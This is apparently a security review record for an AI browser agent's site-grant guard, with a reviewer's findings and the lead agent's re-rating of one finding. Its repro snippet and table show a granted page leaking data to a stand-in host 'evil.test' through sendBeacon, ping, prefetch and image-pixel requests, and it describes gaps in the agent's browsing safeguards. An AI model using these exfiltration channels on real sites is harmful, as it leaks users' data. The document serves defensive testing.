# P4e review

A read-only review of `1dcbd92..432f800` by a reviewer from a different model family than the lead agent, who
built this round. The brief is `docs/handoff/P4E_REVIEW_PROMPT.md`.

## The lead agent's re-rating (Build_Learnings §2.1c)

No P1. The one P2 (a page you allowed can still send its own background requests, such as beacons, pings, images and
prefetches, to other hosts) is re-rated **P3**, and the reviewer's second option is taken: accepted and documented, with a test that
pins the policy down.

- The guard exists so that *Atlas*, which chooses the addresses it opens and can be steered by page text, never goes to a
  site you didn't allow. That holds: no main-frame navigation reached an ungranted host in the reviewer's replay.
- A granted site's own code can only send what it already has: its page, and text you approved typing into it (shown
  verbatim on the card). It could forward the same from its own server, so blocking its third-party requests adds little.
- Blocking cross-site requests would break real sites (lovable.dev calls APIs on other hosts).

Recorded in `docs/KNOWN_LIMITS.md` and `docs/browser/REAL_BROWSER.md`; the test is
`test_a_granted_sites_own_background_requests_are_its_own_business`. The reviewer's P3 (say it in the user docs) is done.

Commits after `432f800` (fixes from the demo, the lessons, this record) were checked by the lead agent's tests and by a
short follow-up review of that range.

## The review as delivered


Independent read-only review with offline reproduction on `FakeSites` + Chromium (`--host-resolver-rules=MAP *.test 127.0.0.1`), temp `HOME`, null keyring. Re-ran `tests/e2e/test_p4e_engine.py` (23/23), `tests/e2e/test_p4e_agent.py` (11/11), `tests/test_p4e_*`, cockpit e2e (8/8), and `web` `browser.test.tsx`.

---

## Findings (by severity)

### P2 — Ungranted hosts still receive **non–main-frame** HTTP from Atlas’s tab

**What:** The CDP `Fetch` guard only pauses **`Document`** at the **main frame**. Subresource and beacon traffic to hosts with no grant is not blocked. A page on a granted origin can still contact `evil.test`.

**Repro** (pattern from `tests/e2e/p4e_site.py`; grant only `supplier.test`, Atlas in control):

```python
# After engine.visit(supplier.../bill) — same setup as test_p4e_engine fixtures
await page.set_content('<button onclick="navigator.sendBeacon(\'http://evil.test:{port}/beacon\',\'exfil\')">x</button>')
await page.click('button')
# evil.received: [('evil.test', 'POST', '/beacon?exfil')]
```

Also reproduced:

| Vector | `evil.test` saw |
|--------|------------------|
| `navigator.sendBeacon` | `POST /beacon?exfil-data` |
| `<a ping="http://evil.test/...">` | `POST /ping?PING` |
| `<link rel=prefetch href="http://evil.test/...">` | `GET /pref` |
| `<img src="http://evil.test/pixel.gif?d=secret">` | `GET /pixel.gif?d=secret` |

**Output:** Fake server logs requests; no main-frame navigation to `evil.test`; existing redirect/pop-up/js/meta/`_blank` tests still pass.

**Why it matters:** This is not “going to” an ungranted site in the top-level sense, but the browser **does** talk to ungranted hosts while Atlas is in control—explicitly called out in the review brief (`sendBeacon`, `prefetch`, `<a ping>`). A hostile or compromised **granted** page can exfiltrate (beacon/ping) without a document navigation.

**Suggested fix:** Either (a) extend interception beyond main-frame `Document`—at minimum `POST`/beacon/ping to hosts that fail `grants.allows(url, READ)` while keeping CDN/script loads workable—or (b) **document as an intentional limit** next to third-party embeds in `KNOWN_LIMITS.md`, with an offline regression that asserts beacons are blocked *or* accepted by policy. Blocking all cross-origin subresources would break normal sites (CDNs); a targeted rule (beacon, ping, prefetch, non-safe `fetch` POST) is more realistic.

**Severity note:** Treat as **P2** (malicious granted page / unusual abuse). Not a bypass of top-level navigation controls.

---

### P3 — Subresource exfil not named in user-facing limits

`docs/browser/REAL_BROWSER.md` and `KNOWN_LIMITS` stress embeds and document navigation; they do not say that **analytics-style channels** to arbitrary hosts may still fire on a granted page. Worth one sentence once product policy is chosen (block vs accept).

---

No **P1** findings in this pass (no ungranted **main-frame** navigation under Atlas control, no snapshot/card path for typed secrets, no never-type bypass on shipped probes, no card/act mismatch beyond tested stale-fingerprint behaviour).

---

## What looks sound

**Navigation guard (main frame)**

- CDP `Fetch` on each redirect hop; `_decide` **fails closed** on errors (`failRequest`).
- Context route closes extra tabs/pop-ups; grant revoked → reload of granted host blocked, `read()` denied.
- `about:blank` allowed; `http(s)://` only at `visit()`; `data:` / `javascript:` refused at open; `file:` / `chrome:` top navigations from a granted page stay blocked (e2e).
- Take-over lifts guard; hand back with tab on evil → `read()` denied; `visit()` to a granted site still works.

**Secrets and never-type**

- `_ELEMENT_JS` does not read `.value`; snapshot line masking + `_hidden_values` + shadow **open** roots (e2e); short PIN uses per-line `(hidden)` without mangling page text (e2e).
- `contenteditable` + `aria-label="Password"` → `never_type_reason` fires.
- Closed shadow: test value not in snapshot (values in closed shadow not walkable—acceptable edge).
- Agent path: passwords/codes/cards refused before any card; injection + tainted `browser_allow_site` (e2e).

**Card vs action**

- `prepare` → fingerprint in `prepared`; `_act` rechecks fingerprint and `ACT` grant; stale ref / page swap after card → no click (e2e).

**Grants**

- IDNA, trailing dot, shared suffixes, subdomain vs look-alike, IP/localhost exact match (`test_p4e_sites.py`); ambiguous URLs denied in policy; page text cannot auto-grant—`page_mentions` + taint on site card (e2e).

**Cockpit**

- Auth + Origin/CSRF on mutating routes; screenshot IDs strict `[a-f0-9]{32}.jpg`; path traversal 404 (`test_p4e_web.py`); cards not grantable for conversation; plain-English UI tests (`browser.test.tsx`).

**Profile**

- `state/browser` on deny list; fs/shell tricks denied (`test_p4e_sites.py`).

**Concurrency / lifecycle**

- Dedicated browser thread + `_op` lock; multi-thread `visit` test; tab close → run stop; `atexit` `close_all`.

**Docs vs code**

- Aligns with `P4E_PROMPT.md` probes (route vs CDP, pop-up route, service workers blocked, downloads off).

---

## Verdict

**Core P4e design is strong:** main-frame escape paths you care about most are covered, tested, and match the handoff probes. Grant model, approval cards, secret masking, and cockpit boundaries hold up under independent replay.

**Merge after P4b:** **Conditional yes** — ship once the **P2 subresource/beacon gap** is either **fixed (narrow blocking)** or **explicitly accepted and documented** with an offline test that encodes the chosen policy. I would not treat it as ignorable P3 without that product decision: your brief singles out `sendBeacon` / ping / prefetch, and they are reproducible today.

I did not run full `scripts/local_ci.sh` or Windows; engine/agent coverage above is the independent navigation/secret/card slice.
